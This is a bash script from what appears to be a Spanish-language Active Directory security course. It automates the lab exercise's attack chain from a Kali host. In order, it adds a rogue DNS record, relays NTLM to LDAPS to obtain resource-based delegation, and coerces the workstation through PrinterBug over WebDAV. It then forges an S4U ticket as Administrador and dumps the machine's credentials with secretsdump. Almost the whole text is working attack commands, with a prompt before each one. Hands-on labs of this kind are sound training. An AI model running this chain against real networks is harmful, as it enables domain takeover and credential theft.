#!/usr/bin/env bash
# run-attack.sh  (Kali) -- pasos B a F del ejercicio WebClient (Tema 4.3).
# Uso: ./run-attack.sh <tu_nombre>1 '<pass>' <IP_WS01> <IP_KALI>
U="${1:?usuario}"; P="${2:?contrasena}"; WS01="${3:?IP de WS01}"; KALI="${4:?IP de Kali}"; DC=10.0.2.5
KX="${KRBRELAYX:-$HOME/krbrelayx}"
[ -d "$KX" ] || git clone https://github.com/dirkjanm/krbrelayx "$KX"
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
paso B "WebClient arrancado en WS01?" "nxc smb $WS01 -u '$U' -p '$P' -M webdav"
paso C "Registro DNS 'kali' -> $KALI en el DNS de AD (cualquier usuario puede crearlo); tarda hasta 3 min" \
  "python3 $KX/dnstool.py -u 'corp.local\\$U' -p '$P' -r kali.corp.local -a add -d $KALI $DC; sleep 180; nslookup kali.corp.local $DC"
otra_terminal D "ntlmrelayx a LDAPS: crea un equipo y le da RBCD sobre quien llegue" \
  "impacket-ntlmrelayx -t ldaps://$DC --delegate-access -smb2support"
paso E "PrinterBug: la cola de impresion de WS01 abre \\\\kali@80\\x por WebDAV (HTTP)" \
  "python3 $KX/printerbug.py 'corp.local/$U:$P'@$WS01 kali@80/x"
echo "    En ntlmrelayx: 'HTTPD(80): ... as CORP/WS01\$ SUCCEED', 'Adding new computer ... XXXXXXXX\$'"
echo "    y 'can now impersonate users on WS01\$'. Si llega por SMB(445): falta el @80 o WebClient esta parado."
echo "    Otro metodo: coercer coerce -u '$U' -p '$P' -d corp.local -t $WS01 -l kali --auth-type http --http-port 80"
read -rp "    Equipo creado (con \$): " EQ; read -rp "    Su contrasena: " EQP
paso F1 "S4U: ticket cifs/ws01 'como Administrador' con el equipo creado" \
  "impacket-getST -spn cifs/ws01.corp.local -impersonate Administrador -dc-ip $DC 'corp.local/$EQ:$EQP'"
paso F2 "Volcar las credenciales de WS01 (ws01.corp.local debe resolver: DNS del DC o /etc/hosts)" \
  "export KRB5CCNAME='Administrador@cifs_ws01.corp.local@CORP.LOCAL.ccache'; impacket-secretsdump -k -no-pass ws01.corp.local"
echo; echo "[R] En el DC: cleanup.ps1 -Equipo ${EQ%\$} ; en WS01: Stop-Service WebClient"
